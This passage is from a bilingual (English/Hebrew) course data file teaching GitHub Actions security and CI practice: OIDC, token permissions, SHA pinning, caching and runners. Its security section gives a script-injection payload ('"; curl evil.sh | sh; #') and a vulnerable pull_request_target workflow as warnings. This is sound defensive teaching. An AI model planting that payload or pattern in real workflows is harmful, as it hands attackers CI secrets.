window.INFRA = window.INFRA || { lessons: [], glossary: [], scenarios: [] };
// CI/CD deep dives: GitHub Actions in production, release engineering, DORA metrics, the IaC landscape.
// Note: GitHub Actions expressions are written as \${{ ... }} inside template literals so this file parses.

/* ------------------------------------------------------------------ 1. GitHub Actions in production */
window.INFRA.lessons.push({
  id: "cicd-github-actions",
  track: "cloud",
  order: 60,
  icon: "⚙️",
  level: 3,
  minutes: 16,
  title: { en: "GitHub Actions in Production", he: "GitHub Actions בפרודקשן" },
  tldr: {
    en: "A workflow is code that runs with your cloud credentials: federate with OIDC instead of storing keys, give GITHUB_TOKEN the minimum permissions, pin third-party actions by commit SHA, never run fork code with secrets, and make runners ephemeral.",
    he: "Workflow הוא קוד שרץ עם ה-credentials שלך לענן: עובדים עם OIDC במקום לשמור מפתחות, נותנים ל-GITHUB_TOKEN את ההרשאות המינימליות, נועלים actions חיצוניים לפי commit SHA, אף פעם לא מריצים קוד מ-fork עם secrets, ו-runner-ים הם ephemeral."
  },
  intro: {
    en: `<p>You're asked to add a deploy job to a repo. The quickest way takes ten minutes: create an AWS key, paste it into the repo's secrets, copy an action from a blog post, and push. It works on the first run, and nobody looks at that file again.</p>
<p>A few months later the action's author is hacked, and the key is in someone else's hands. This lesson builds the same deploy so that there is no key to steal. By the end you'll be able to read a workflow file, say what each job is allowed to touch, and make it safe, fast and shared between many repos.</p>`,
    he: `<p>ביקשו ממך להוסיף job של deploy ל-repo. הדרך המהירה לוקחת עשר דקות: יוצרים מפתח ב-AWS, מדביקים אותו ב-secrets של ה-repo, מעתיקים action מאיזה בלוג, ועושים push. זה עובד בריצה הראשונה, ואף אחד לא מסתכל שוב על הקובץ.</p>
<p>כמה חודשים אחר כך פורצים לכותב של ה-action, והמפתח נמצא אצל מישהו אחר. בשיעור הזה נבנה את אותו deploy כך שלא יהיה מפתח לגנוב. בסוף תדע לקרוא קובץ workflow, להגיד במה כל job רשאי לגעת, ולעשות אותו בטוח, מהיר ומשותף להרבה repos.</p>`
  },
  analogy: {
    en: "Your CI system is a robot with the master key to the building. Every action you pull in with <code>uses:</code> is a stranger you let ride along with the robot. Pinning by tag is trusting a name badge (anyone who steals the badge printer can reprint it); pinning by SHA is checking a fingerprint. OIDC means the robot gets a visitor pass that expires in an hour instead of carrying a copy of the master key forever.",
    he: "מערכת ה-CI שלך היא רובוט עם המפתח הראשי לבניין. כל action שאתה עושה לו <code>uses:</code> הוא זר שאתה נותן לו לנסוע עם הרובוט. נעילה לפי tag זה לסמוך על תג שם (מי שגונב את מכונת התגים מדפיס חדש); נעילה לפי SHA זה לבדוק טביעת אצבע. OIDC אומר שהרובוט מקבל אישור כניסה שפג אחרי שעה, במקום להסתובב לנצח עם עותק של המפתח הראשי."
  },
  sections: [
    {
      h: { en: "What runs, and what it's allowed to touch", he: "מה רץ, ובמה מותר לו לגעת" },
      body: {
        en: `<p>First, the parts. A <strong>workflow</strong> is a YAML file in <code>.github/workflows/*.yml</code>, and an <strong>event</strong> starts it: <code>push</code>, <code>pull_request</code>, <code>workflow_dispatch</code> (a manual run), <code>schedule</code>, <code>release</code> and others. It contains <strong>jobs</strong>, which run in parallel on separate machines called <strong>runners</strong>, unless you chain them with <code>needs:</code>. On GitHub-hosted runners each job gets a fresh VM.</p>
<p>A job is a list of <strong>steps</strong>. A step is either <code>run:</code>, a shell command, or <code>uses:</code>, an action. An action is someone else's code, and it runs with all the privileges of your job. So the important question is what those privileges are, and the event decides. In this table, look for the row where strangers' pull requests and secrets come together:</p>
<table>
<tr><th>Trigger</th><th>Code that runs</th><th>Secrets?</th><th>GITHUB_TOKEN</th></tr>
<tr><td><code>push</code> to main</td><td>your merged code</td><td>yes</td><td>as configured</td></tr>
<tr><td><code>pull_request</code> from a branch in the repo</td><td>PR code</td><td>yes</td><td>as configured</td></tr>
<tr><td><code>pull_request</code> from a <strong>fork</strong></td><td>PR code (untrusted)</td><td><strong>no</strong></td><td>read-only</td></tr>
<tr><td><code>pull_request_target</code></td><td>workflow from the <strong>default</strong> branch</td><td><strong>yes</strong></td><td>can write</td></tr>
</table>
<p>A pull request from a fork is code from someone you don't know, so GitHub gives it no secrets. The last row is the exception: it starts from the same stranger's PR, but has secrets and a write token. We'll come back to it, because that's where people get hurt.</p>
<p>Two defaults are worth knowing on the first day. The <code>timeout-minutes</code> of a job is <strong>360</strong>, so a hung test burns 6 hours of minutes; set 15-30. And organizations created after February 2023 get a read-only <code>GITHUB_TOKEN</code> by default, while older ones often still have the permissive read/write default.</p>
<blockquote>💡 Real world: treat <code>.github/workflows/</code> as production code. Put it under CODEOWNERS of the platform or security team, because a one-line change there can send your cloud credentials anywhere.</blockquote>
<p>Those cloud credentials are the most valuable thing a job holds. Can it deploy without holding any?</p>`,
        he: `<p>קודם, החלקים. <strong>Workflow</strong> הוא קובץ YAML בתיקייה <code>.github/workflows/*.yml</code>, ומפעיל אותו <strong>event</strong>: <code>push</code>, <code>pull_request</code>, <code>workflow_dispatch</code> (הפעלה ידנית), <code>schedule</code>, <code>release</code> ואחרים. הוא מכיל <strong>jobs</strong>, שרצים במקביל על מכונות נפרדות שנקראות <strong>runners</strong>, אלא אם שרשרת אותם עם <code>needs:</code>. ב-runners של GitHub כל job מקבל VM טרי.</p>
<p>job הוא רשימה של <strong>steps</strong>. כל step הוא או <code>run:</code>, פקודת shell, או <code>uses:</code>, שמפעיל action. ה-action הוא קוד של מישהו אחר, והוא רץ עם כל ההרשאות של ה-job שלך. לכן השאלה החשובה היא מה ההרשאות האלה, וה-event הוא שקובע. בטבלה, חפש את השורה שבה PR של אדם זר ו-secrets נפגשים:</p>
<table>
<tr><th>Trigger</th><th>איזה קוד רץ</th><th>Secrets?</th><th>GITHUB_TOKEN</th></tr>
<tr><td><code>push</code> ל-main</td><td>הקוד שעבר merge</td><td>כן</td><td>לפי ההגדרה</td></tr>
<tr><td><code>pull_request</code> מ-branch בתוך ה-repo</td><td>קוד ה-PR</td><td>כן</td><td>לפי ההגדרה</td></tr>
<tr><td><code>pull_request</code> מ-<strong>fork</strong></td><td>קוד ה-PR (לא אמין)</td><td><strong>לא</strong></td><td>read-only</td></tr>
<tr><td><code>pull_request_target</code></td><td>ה-workflow מ-<strong>branch ברירת המחדל</strong> של ה-repo</td><td><strong>כן</strong></td><td>יכול לכתוב</td></tr>
</table>
<p>PR מ-fork הוא קוד של מישהו שאתה לא מכיר, ולכן GitHub לא נותן לו secrets. השורה האחרונה היא היוצא מן הכלל: היא מתחילה מאותו PR של אדם זר, אבל יש לה secrets ו-token שיכול לכתוב. נחזור אליה, כי שם אנשים נפגעים.</p>
<p>שתי ברירות מחדל כדאי להכיר מהיום הראשון. ה-<code>timeout-minutes</code> של job הוא <strong>360</strong>, ולכן טסט תקוע שורף 6 שעות של דקות; הגדר 15 עד 30. וארגונים שנוצרו אחרי פברואר 2023 מקבלים <code>GITHUB_TOKEN</code> שהוא read-only כברירת מחדל, בעוד שלארגונים ותיקים יש לא פעם עדיין את ברירת המחדל המתירנית של read/write.</p>
<blockquote>💡 מהשטח: התייחס ל-<code>.github/workflows/</code> כמו לקוד פרודקשן. שים אותו תחת CODEOWNERS של צוות ה-platform או ה-security, כי שינוי של שורה אחת שם יכול לשלוח את ה-credentials שלך לענן לכל מקום.</blockquote>
<p>ה-credentials האלה הם הדבר הכי יקר שיש ל-job. האם הוא יכול לעשות deploy בלי להחזיק אותם?</p>`
      }
    },
    {
      h: { en: "OIDC: deploying without a stored key", he: "OIDC: לעשות deploy בלי מפתח שמור" },
      body: {
        en: `<p>Yes. Instead of keeping a key, the job proves who it is, and the cloud gives it a temporary one. With <code>permissions: id-token: write</code>, the job asks GitHub (<code>https://token.actions.githubusercontent.com</code>) for a JWT, a signed statement. Its <code>sub</code> claim says exactly who is asking: <code>repo:acme/api:ref:refs/heads/main</code>, <code>repo:acme/api:environment:production</code> or <code>repo:acme/api:pull_request</code>. The cloud verifies the signature and returns short-lived credentials (AWS default: 1 hour).</p>
<p>In <strong>AWS</strong> you register GitHub as an IAM OIDC provider, and write a trust policy on the role. The part that protects you is <code>Condition</code>:</p>
<pre>{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringEquals": {
        "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
        "token.actions.githubusercontent.com:sub": "repo:acme/api:environment:production"
      }
    }
  }]
}</pre>
<p>Only a job of the repo <code>acme/api</code>, running in the <code>production</code> environment, can take this role. In the workflow you name the role, and there is no secret anywhere:</p>
<pre>- uses: aws-actions/configure-aws-credentials@&lt;sha&gt;  # v6
  with:
    role-to-assume: arn:aws:iam::123456789012:role/gha-api-deploy
    aws-region: eu-central-1
    role-duration-seconds: 900</pre>
<p>One detail changed in 2026. In repositories created after July 15, 2026, or renamed or transferred since then, <code>sub</code> also includes the numeric IDs of the owner and the repo, for example <code>repo:acme@123456/api@456789:environment:production</code>. This stops someone who takes over an old name from passing as you. If the role refuses a job in a new repo, check this first.</p>
<p>The other clouds use the same idea with other names. In <strong>Azure</strong> it's a federated credential on an app registration or a user-assigned managed identity: issuer <code>https://token.actions.githubusercontent.com</code>, subject <code>repo:acme/api:environment:production</code>, audience <code>api://AzureADTokenExchange</code>. Then <code>azure/login</code> needs only <code>client-id</code>, <code>tenant-id</code> and <code>subscription-id</code>, with no client secret.</p>
<p>In <strong>GCP</strong> it's a Workload Identity Pool with an OIDC provider and an <strong>attribute condition</strong> such as <code>assertion.repository == 'acme/api'</code>. Then <code>google-github-actions/auth</code> gets <code>workload_identity_provider: projects/123456/locations/global/workloadIdentityPools/github/providers/github</code>.</p>
<blockquote>⚠️ Production tip: the security of OIDC is all in the condition. <code>StringLike "repo:acme/*"</code> lets any repo in the org take your prod role, including a new one that an attacker with repo-create rights just made. Pin the exact repo plus <code>environment:production</code>, and give PR builds a separate read-only role.</blockquote>
<p>The key is gone. But the job still has a GitHub token, still runs other people's actions, and there is still that last row in the table.</p>`,
        he: `<p>כן. במקום לשמור מפתח, ה-job מוכיח מי הוא, והענן נותן לו מפתח זמני. עם <code>permissions: id-token: write</code>, ה-job מבקש מ-GitHub (בכתובת <code>https://token.actions.githubusercontent.com</code>) JWT, הצהרה חתומה. ה-claim שנקרא <code>sub</code> אומר בדיוק מי מבקש: <code>repo:acme/api:ref:refs/heads/main</code>, או <code>repo:acme/api:environment:production</code>, או <code>repo:acme/api:pull_request</code>. הענן מאמת את החתימה ומחזיר credentials קצרי-מועד (ב-AWS ברירת המחדל היא שעה).</p>
<p>ב-<strong>AWS</strong> רושמים את GitHub כ-OIDC provider ב-IAM, וכותבים trust policy על ה-role. החלק ששומר עליך הוא <code>Condition</code>:</p>
<pre>{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringEquals": {
        "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
        "token.actions.githubusercontent.com:sub": "repo:acme/api:environment:production"
      }
    }
  }]
}</pre>
<p>רק job של ה-repo <code>acme/api</code>, שרץ בסביבת <code>production</code>, יכול לקבל את ה-role הזה. ב-workflow כותבים את שם ה-role, ואין secret בשום מקום:</p>
<pre>- uses: aws-actions/configure-aws-credentials@&lt;sha&gt;  # v6
  with:
    role-to-assume: arn:aws:iam::123456789012:role/gha-api-deploy
    aws-region: eu-central-1
    role-duration-seconds: 900</pre>
<p>פרט אחד השתנה ב-2026. ב-repos שנוצרו אחרי 15 ביולי 2026, או ששינו שם או בעלים מאז, <code>sub</code> כולל גם את המזהים המספריים של הבעלים ושל ה-repo, למשל <code>repo:acme@123456/api@456789:environment:production</code>. כך מי שמשתלט על שם ישן לא יכול להתחזות אליך. אם ה-role דוחה job ב-repo חדש, בדוק קודם את זה.</p>
<p>בעננים האחרים זה אותו רעיון בשמות אחרים. ב-<strong>Azure</strong> זה federated credential על app registration או על user-assigned managed identity: ה-issuer הוא <code>https://token.actions.githubusercontent.com</code>, ה-subject הוא <code>repo:acme/api:environment:production</code>, וה-audience הוא <code>api://AzureADTokenExchange</code>. אחר כך <code>azure/login</code> צריך רק <code>client-id</code>, <code>tenant-id</code> ו-<code>subscription-id</code>, בלי client secret.</p>
<p>ב-<strong>GCP</strong> זה Workload Identity Pool עם OIDC provider ועם <strong>attribute condition</strong> כמו <code>assertion.repository == 'acme/api'</code>. אחר כך <code>google-github-actions/auth</code> מקבל <code>workload_identity_provider: projects/123456/locations/global/workloadIdentityPools/github/providers/github</code>.</p>
<blockquote>⚠️ טיפ לפרודקשן: כל האבטחה של OIDC נמצאת ב-condition. <code>StringLike "repo:acme/*"</code> נותן לכל repo בארגון לקבל את ה-role של פרוד, כולל repo חדש שפתח עכשיו תוקף עם הרשאה ליצור repos. נעל את ה-repo המדויק ועוד <code>environment:production</code>, ותן ל-builds של PR role נפרד שהוא read-only.</blockquote>
<p>המפתח נעלם. אבל ל-job עדיין יש token של GitHub, הוא עדיין מריץ actions של אחרים, ונשארה גם השורה האחרונה בטבלה.</p>`
      }
    },
    {
      h: { en: "Three doors to close: the token, the actions, the fork", he: "שלוש דלתות לסגור: ה-token, ה-actions וה-fork" },
      body: {
        en: `<p><strong>1. Scope the token.</strong> Set the workflow's default to nothing, and give each job only what it needs. Notice how little the test job gets:</p>
<pre>permissions: {}            # workflow level: no scopes at all
jobs:
  test:
    permissions:
      contents: read
  release:
    permissions:
      contents: write        # create tag + GitHub release
      id-token: write        # OIDC to the cloud
      packages: write        # push to ghcr.io</pre>
<p>If a test dependency turns out to be malicious, it can read the code and nothing else. Only the release job can write.</p>
<p><strong>2. Pin actions by full commit SHA.</strong> A tag such as <code>v4</code> is only a pointer, and its owner can move it. In March 2025 attackers moved every tag of <code>tj-actions/changed-files</code> (used by ~23,000 repos, CVE-2025-30066) to a commit that dumped the runner's memory, secrets included, into the build logs. Repos that were pinned to a SHA weren't affected. Pinning looks like this:</p>
<pre>- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683  # v4.2.2</pre>
<p>The comment is for people, the SHA is what runs. Let Dependabot (<code>package-ecosystem: github-actions</code>) or Renovate update the SHAs in PRs. Enforce it with the org setting "require actions to be pinned to a full-length commit SHA", plus an allow-list of actions.</p>
<p><strong>3. Never run untrusted code in a privileged context.</strong> This is the last row of the table. <code>pull_request_target</code> exists so that a workflow can label or comment on PRs from forks, so it has secrets and a write token. The classic "pwn request" uses it to check out the PR's own code and build it. Find the two lines that become dangerous together:</p>
<pre>on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@&lt;sha&gt;
        with:
          ref: \${{ github.event.pull_request.head.sha }}   # attacker's code...
      - run: npm install &amp;&amp; npm test                      # ...runs with your secrets</pre>
<p>A <code>preinstall</code> script in the attacker's <code>package.json</code> now owns your secrets. Since v7, <code>actions/checkout</code> refuses this checkout by default, but an older pinned version or a plain <code>git fetch</code> doesn't.</p>
<p>The same mistake has a smaller form, <strong>script injection</strong>. <code>run: echo "\${{ github.event.pull_request.title }}"</code> pastes the attacker's text straight into bash, and a title like <code>"; curl evil.sh | sh; #</code> is executed. Pass it through a variable instead: <code>env: TITLE: \${{ github.event.pull_request.title }}</code>, and then <code>"$TITLE"</code>.</p>
<blockquote>⚠️ Production tip: scan your workflows in CI. <code>zizmor</code> flags unpinned actions, dangerous uses of <code>pull_request_target</code>, template injection and over-broad permissions within seconds. <code>actionlint</code> adds syntax checks and also catches script injection.</blockquote>
<p>Now it's safe. The next complaint will be that it's slow.</p>`,
        he: `<p><strong>1. להגביל את ה-token.</strong> מגדירים ל-workflow ברירת מחדל ריקה, ונותנים לכל job רק את מה שהוא צריך. שים לב כמה מעט מקבל ה-job של הטסטים:</p>
<pre>permissions: {}            # workflow level: no scopes at all
jobs:
  test:
    permissions:
      contents: read
  release:
    permissions:
      contents: write        # create tag + GitHub release
      id-token: write        # OIDC to the cloud
      packages: write        # push to ghcr.io</pre>
<p>אם מתברר ש-dependency של הטסטים זדוני, הוא יכול לקרוא את הקוד ותו לא. רק ה-job של ה-release יכול לכתוב.</p>
<p><strong>2. לנעול actions לפי commit SHA מלא.</strong> tag כמו <code>v4</code> הוא רק מצביע, והבעלים שלו יכול להזיז אותו. במרץ 2025 תוקפים הזיזו את כל ה-tags של <code>tj-actions/changed-files</code> (בשימוש של ~23,000 repos, חולשה CVE-2025-30066) ל-commit ששפך את הזיכרון של ה-runner, כולל secrets, ללוגים של ה-build. repos שהיו נעולים על SHA לא נפגעו. ככה נראית נעילה:</p>
<pre>- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683  # v4.2.2</pre>
<p>ההערה היא לבני אדם, וה-SHA הוא מה שרץ. תן ל-Dependabot (עם <code>package-ecosystem: github-actions</code>) או ל-Renovate לעדכן את ה-SHA-ים דרך PR-ים. אכוף את זה עם הגדרת הארגון שמחייבת נעילה ל-SHA מלא, יחד עם allow-list של actions.</p>
<p><strong>3. אף פעם לא להריץ קוד לא אמין בהקשר עם הרשאות.</strong> זאת השורה האחרונה בטבלה. <code>pull_request_target</code> קיים כדי ש-workflow יוכל לשים label או להגיב על PR מ-fork, ולכן יש לו secrets ו-token שיכול לכתוב. ה-"pwn request" הקלאסי משתמש בו כדי לעשות checkout לקוד של ה-PR עצמו ולבנות אותו. מצא את שתי השורות שנעשות מסוכנות ביחד:</p>
<pre>on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@&lt;sha&gt;
        with:
          ref: \${{ github.event.pull_request.head.sha }}   # attacker's code...
      - run: npm install &amp;&amp; npm test                      # ...runs with your secrets</pre>
<p>סקריפט <code>preinstall</code> ב-<code>package.json</code> של התוקף שולט עכשיו ב-secrets שלך. מגרסה v7, הפעולה <code>actions/checkout</code> מסרבת ל-checkout כזה כברירת מחדל, אבל גרסה ישנה שנעולה אצלך או <code>git fetch</code> רגיל לא יסרבו.</p>
<p>לאותה טעות יש צורה קטנה יותר, <strong>script injection</strong>. השורה <code>run: echo "\${{ github.event.pull_request.title }}"</code> מדביקה את הטקסט של התוקף ישר ל-bash, וכותרת כמו <code>"; curl evil.sh | sh; #</code> פשוט רצה. במקום זה מעבירים דרך משתנה: <code>env: TITLE: \${{ github.event.pull_request.title }}</code>, ואז <code>"$TITLE"</code>.</p>
<blockquote>⚠️ טיפ לפרודקשן: סרוק את ה-workflows עצמם ב-CI. הכלי <code>zizmor</code> מסמן תוך שניות actions לא נעולים, שימוש מסוכן ב-<code>pull_request_target</code>, הזרקת templates והרשאות רחבות מדי. הכלי <code>actionlint</code> מוסיף בדיקות תחביר, וגם תופס script injection.</blockquote>
<p>עכשיו זה בטוח. התלונה הבאה תהיה שזה איטי.</p>`
      }
    },
    {
      h: { en: "Speed: caching, matrix, concurrency", he: "מהירות: caching, matrix ו-concurrency" },
      body: {
        en: `<p>Most of a slow pipeline is repeated work, or work that waits in line for no reason. This CI workflow deals with both. Look for four things: <code>concurrency</code>, <code>timeout-minutes</code>, <code>matrix</code> and <code>cache</code>:</p>
<pre>name: ci
on: [pull_request]
concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.event.pull_request.number }}
  cancel-in-progress: true          # new push cancels the stale run
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    strategy:
      fail-fast: false
      matrix:
        node: [22, 24]
        shard: [1, 2, 3, 4]
    steps:
      - uses: actions/checkout@&lt;sha&gt;
      - uses: actions/setup-node@&lt;sha&gt;
        with: { node-version: "\${{ matrix.node }}", cache: npm }
      - run: npm ci
      - run: npx jest --shard=\${{ matrix.shard }}/4</pre>
<p><strong>Cache.</strong> <code>cache: npm</code> saves the downloaded packages, with a key made from the hash of the lockfile. When you write a key yourself, it's <code>hashFiles('**/package-lock.json')</code>. A repo gets 10 GB of cache by default, and entries that nobody used for 7 days are deleted. A PR can read the cache of its base branch, but writes only to its own scope, so a malicious PR can't poison the cache of main.</p>
<p><strong>Matrix.</strong> The same job runs once for each combination, here 2 versions × 4 shards = 8 jobs, and the limit is 256. Splitting a 24-minute suite into 8 shards takes about 4 minutes on the clock. You pay for the same minutes, plus the setup of each shard.</p>
<p><strong>Concurrency.</strong> On a PR, a new push makes the previous run useless, so <code>cancel-in-progress: true</code> stops it. A deploy is the opposite case, because you don't want to cut it in the middle. Use a group like <code>deploy-production</code> with <code>cancel-in-progress: false</code>: one deploy runs, one waits, and a newer one replaces the one that waits. Two deploys never race on the same environment. If each of them must run, <code>queue: max</code> keeps up to 100 in line.</p>
<p><strong>Path filters.</strong> In a monorepo, <code>on: pull_request: paths: ['services/api/**']</code> stops every PR from running every pipeline. Add one required "summary" job, so that branch protection still works when a workflow is skipped.</p>
<p>All of this assumes a machine that runs the job. Whose machine is it, and what does it cost?</p>`,
        he: `<p>רוב הזמן ב-pipeline איטי הולך על עבודה שחוזרת על עצמה, או על עבודה שמחכה בתור בלי סיבה. ה-workflow הזה מטפל בשתיהן. חפש ארבעה דברים: <code>concurrency</code>, <code>timeout-minutes</code>, <code>matrix</code> ו-<code>cache</code>:</p>
<pre>name: ci
on: [pull_request]
concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.event.pull_request.number }}
  cancel-in-progress: true          # new push cancels the stale run
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    strategy:
      fail-fast: false
      matrix:
        node: [22, 24]
        shard: [1, 2, 3, 4]
    steps:
      - uses: actions/checkout@&lt;sha&gt;
      - uses: actions/setup-node@&lt;sha&gt;
        with: { node-version: "\${{ matrix.node }}", cache: npm }
      - run: npm ci
      - run: npx jest --shard=\${{ matrix.shard }}/4</pre>
<p><strong>Cache.</strong> השורה <code>cache: npm</code> שומרת את החבילות שהורדו, עם מפתח שנוצר מה-hash של ה-lockfile. כשכותבים את המפתח לבד, זה <code>hashFiles('**/package-lock.json')</code>. כל repo מקבל 10 GB של cache כברירת מחדל, ורשומות שאף אחד לא השתמש בהן 7 ימים נמחקות. PR יכול לקרוא את ה-cache של branch היעד (ה-base), אבל כותב רק ל-scope שלו, ולכן PR זדוני לא יכול להרעיל את ה-cache של main.</p>
<p><strong>Matrix.</strong> אותו job רץ פעם אחת לכל צירוף, כאן 2 גרסאות × 4 shards = 8 jobs, והמגבלה היא 256. חלוקה של suite שלוקח 24 דקות ל-8 shards נותנת בערך 4 דקות בשעון. משלמים על אותן דקות, ועוד על ה-setup של כל shard.</p>
<p><strong>Concurrency.</strong> ב-PR, כל push חדש הופך את הריצה הקודמת למיותרת, ולכן <code>cancel-in-progress: true</code> עוצר אותה. deploy הוא המקרה ההפוך, כי לא רוצים לחתוך אותו באמצע. השתמש ב-group כמו <code>deploy-production</code> עם <code>cancel-in-progress: false</code>: אחד רץ, אחד מחכה, וחדש מחליף את זה שמחכה. כך שני deploys אף פעם לא מתחרים על אותה סביבה. אם כל אחד מהם חייב לרוץ, <code>queue: max</code> שומר עד 100 בתור.</p>
<p><strong>Path filters.</strong> ב-monorepo, <code>on: pull_request: paths: ['services/api/**']</code> מונע מכל PR להריץ כל pipeline. הוסף job אחד של "summary" שהוא required, כדי שה-branch protection ימשיך לעבוד גם כש-workflow מדולג.</p>
<p>כל זה מניח שיש מכונה שמריצה את ה-job. של מי המכונה, וכמה היא עולה?</p>`
      }
    },
    {
      h: { en: "Runners: whose machine, and what it costs", he: "Runners: של מי המכונה, וכמה היא עולה" },
      body: {
        en: `<p>By default it's GitHub's. A <strong>GitHub-hosted</strong> runner is a fresh VM for each job, destroyed afterwards, and that makes it the safest choice. It's free on public repos (standard runners) and billed per minute on private ones.</p>
<p>Each plan includes a monthly amount in dollars: $12 (Free), $18 (Team) or $300 (Enterprise Cloud). On a standard Linux runner that is 2,000, 3,000 or 50,000 minutes. A Windows minute costs about 1.7× a Linux one, and a macOS minute about 10×, so an iOS pipeline is often the biggest line on the bill. Larger runners (4-64 vCPU, GPU, ARM) cost more per minute, but often finish sooner.</p>
<p><strong>Self-hosted</strong> runners make sense when you need a private network (deploying into a VPC with no public endpoint), special hardware, or very high volume. Now the machine is your responsibility, and there are three rules:</p>
<ul>
<li><strong>Ephemeral only</strong> (<code>./config.sh --ephemeral</code>): one job, then the runner deregisters and the machine is destroyed. On a permanent runner, job N can plant a backdoor that steals the secrets of job N+1.</li>
<li><strong>Never</strong> attach them to public repos, because any PR from a fork can run code on them.</li>
<li>Separate runner groups by trust level (PR builds and prod deploys), each limited to specific repos.</li>
</ul>
<p>If you already run Kubernetes, <strong>Actions Runner Controller (ARC)</strong> does this for you. It creates ephemeral runners as Pods, according to the job queue. In the second command, look at the minimum and the maximum:</p>
<pre>helm install arc --namespace arc-systems --create-namespace \\
  oci://ghcr.io/actions/actions-runner-controller-charts/gha-runner-scale-set-controller

helm install arc-linux --namespace arc-runners --create-namespace \\
  --set githubConfigUrl="https://github.com/acme" \\
  --set githubConfigSecret=gh-app-secret \\
  --set minRunners=0 --set maxRunners=50 \\
  oci://ghcr.io/actions/actions-runner-controller-charts/gha-runner-scale-set

# workflow:  runs-on: arc-linux</pre>
<p>With <code>minRunners=0</code> you pay nothing while no job is waiting, and <code>maxRunners=50</code> is the ceiling. A workflow picks this group with <code>runs-on: arc-linux</code>.</p>
<blockquote>💡 Real world: authenticate ARC with a GitHub App, not a PAT. Put the runner Pods on their own node pool, with no IAM role beyond what builds need, and block their access to the cloud metadata endpoint (169.254.169.254). Otherwise every build inherits the node's cloud identity. Docker-in-Docker needs privileged Pods, so prefer rootless BuildKit. Kaniko, once a common alternative, was archived in 2025.</blockquote>
<p>One repo is now in good shape. What about the other 199?</p>`,
        he: `<p>כברירת מחדל, של GitHub. runner מסוג <strong>GitHub-hosted</strong> הוא VM טרי לכל job, שנמחק בסוף, ולכן זו הבחירה הכי בטוחה. הוא חינם ב-repos ציבוריים (runners סטנדרטיים), ומחויב לפי דקה ב-repos פרטיים.</p>
<p>כל תוכנית כוללת סכום חודשי בדולרים: $12 ב-Free, $18 ב-Team ו-$300 ב-Enterprise Cloud. ב-runner סטנדרטי של Linux אלה 2,000 דקות, 3,000 דקות או 50,000 דקות. דקת Windows עולה בערך פי 1.7 מדקת Linux, ודקת macOS בערך פי 10, ולכן pipeline של iOS הוא לא פעם השורה הכי גדולה בחשבון. Larger runners (בין 4 ל-64 vCPU, או GPU, או ARM) עולים יותר לדקה, אבל לרוב מסיימים מוקדם יותר.</p>
<p>runners מסוג <strong>self-hosted</strong> הגיוניים כשצריך רשת פרטית (deploy לתוך VPC בלי endpoint ציבורי), חומרה מיוחדת או נפח גבוה מאוד. עכשיו המכונה באחריותך, ויש שלושה כללים:</p>
<ul>
<li><strong>רק ephemeral</strong> (<code>./config.sh --ephemeral</code>): job אחד, ואז ה-runner מבטל את הרישום שלו והמכונה נהרסת. ב-runner קבוע, job מספר N יכול לשתול backdoor שגונב את ה-secrets של job מספר N+1.</li>
<li><strong>אף פעם</strong> לא מחברים אותם ל-repos ציבוריים, כי כל PR מ-fork יכול להריץ עליהם קוד.</li>
<li>מפרידים runner groups לפי רמת אמון (builds של PR לחוד, deploys לפרוד לחוד), וכל אחת מוגבלת ל-repos מסוימים.</li>
</ul>
<p>אם כבר יש לך Kubernetes, <strong>Actions Runner Controller (ARC)</strong> עושה את זה בשבילך. הוא יוצר runners ephemeral בתור Pods, לפי תור ה-jobs. בפקודה השנייה, הסתכל על המינימום ועל המקסימום:</p>
<pre>helm install arc --namespace arc-systems --create-namespace \\
  oci://ghcr.io/actions/actions-runner-controller-charts/gha-runner-scale-set-controller

helm install arc-linux --namespace arc-runners --create-namespace \\
  --set githubConfigUrl="https://github.com/acme" \\
  --set githubConfigSecret=gh-app-secret \\
  --set minRunners=0 --set maxRunners=50 \\
  oci://ghcr.io/actions/actions-runner-controller-charts/gha-runner-scale-set

# workflow:  runs-on: arc-linux</pre>
<p>עם <code>minRunners=0</code> לא משלמים כלום כשאף job לא מחכה, ו-<code>maxRunners=50</code> הוא התקרה. workflow בוחר בקבוצה הזאת עם <code>runs-on: arc-linux</code>.</p>
<blockquote>💡 מהשטח: אמת את ARC עם GitHub App, לא עם PAT. שים את ה-Pods של ה-runners על node pool משלהם, בלי IAM role מעבר למה שה-builds צריכים, וחסום להם את ה-metadata endpoint של הענן (169.254.169.254). אחרת כל build יורש את הזהות של ה-node בענן. Docker-in-Docker דורש Pods מסוג privileged, ולכן עדיף BuildKit במצב rootless. Kaniko, שהיה פעם חלופה נפוצה, עבר ל-archive ב-2025.</blockquote>
<p>repo אחד נמצא עכשיו במצב טוב. ומה עם 199 האחרים?</p>`
      }
    },
    {
      h: { en: "One pipeline for 200 repos", he: "pipeline אחד ל-200 repos" },
      body: {
        en: `<p>If each of the 200 repos has its own copy of the deploy YAML, the copies drift apart within months. A <strong>reusable workflow</strong> is one central, versioned pipeline that repos call like a function. Here is the function, with two inputs:</p>
<pre># acme/platform-workflows/.github/workflows/deploy.yml
on:
  workflow_call:
    inputs:
      service: { type: string, required: true }
      environment: { type: string, required: true }
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: \${{ inputs.environment }}
    permissions: { contents: read, id-token: write }
    steps:
      - run: echo "deploying \${{ inputs.service }}"</pre>
<p>And here is the call from a product repo. It's pinned by SHA, like any other action:</p>
<pre># caller in acme/api
jobs:
  prod:
    uses: acme/platform-workflows/.github/workflows/deploy.yml@&lt;sha&gt;
    with: { service: api, environment: production }
    secrets: inherit</pre>
